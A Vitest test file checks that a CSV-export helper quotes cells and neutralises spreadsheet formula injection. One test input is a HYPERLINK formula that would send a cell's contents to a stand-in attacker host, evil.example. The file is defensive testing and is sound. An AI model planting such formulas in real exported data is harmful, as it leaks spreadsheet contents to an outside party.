import { describe, expect, it } from "vitest";
import { csvCell } from "./csv";

describe("a CSV cell Backstage writes", () => {
  it("is quoted, and text a spreadsheet would run as a formula is kept as text; numbers stay numbers", () => {
    expect(csvCell('Lena "DJ" K')).toBe('"Lena ""DJ"" K"');
    expect(csvCell(null)).toBe('""');
    // A name is whatever the sign-in provider says: a buyer can be called a formula.
    expect(csvCell('=HYPERLINK("https://evil.example/?"&A1,"open")')).toBe(`"'=HYPERLINK(""https://evil.example/?""&A1,""open"")"`);
    for (const lead of ["+", "-", "@", "\t", "\r"]) expect(csvCell(`${lead}cmd`)).toBe(`"'${lead}cmd"`);
    expect(csvCell(-12.5)).toBe('"-12.5"');
    expect(csvCell(19)).toBe('"19"');
  });
});
